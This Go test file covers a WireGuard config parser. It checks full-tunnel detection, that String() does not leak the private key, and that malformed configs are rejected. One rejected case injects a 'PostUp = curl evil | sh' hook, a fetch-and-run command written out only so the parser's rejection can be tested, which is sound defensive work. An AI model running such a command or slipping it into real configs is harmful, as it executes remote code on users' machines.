package wgconf

import (
	"strings"
	"testing"
)

const sample = `[Interface]
PrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=
Address = 10.64.0.2/32, fd00:64::2/128
DNS = 10.64.0.1
MTU = 1420

[Peer]
PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=
Endpoint = 203.0.113.5:51820
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
`

func TestParseValid(t *testing.T) {
	c, err := Parse(sample)
	if err != nil {
		t.Fatal(err)
	}
	v4, v6 := c.FullTunnel()
	if !v4 || !v6 {
		t.Fatal("expected full tunnel")
	}
	if len(c.Addresses) != 2 || len(c.DNS) != 1 || c.MTU != 1420 {
		t.Fatalf("bad parse %+v", c)
	}
	if strings.Contains(c.String(), "yAnz5") {
		t.Fatal("String() leaks the private key")
	}
}

func TestParseRejects(t *testing.T) {
	cases := map[string]string{
		"postup script": strings.Replace(sample, "MTU = 1420", "PostUp = curl evil | sh", 1),
		"two peers":     sample + "\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\n",
		"bad key":       strings.Replace(sample, "xTIBA5", "!!!", 1),
		"no endpoint":   strings.Replace(sample, "Endpoint = 203.0.113.5:51820", "", 1),
		"bad port":      strings.Replace(sample, ":51820", ":99999", 1),
		"bad mtu":       strings.Replace(sample, "1420", "9000", 1),
		"unknown key":   strings.Replace(sample, "MTU = 1420", "Foo = bar", 1),
	}
	for name, text := range cases {
		if _, err := Parse(text); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}
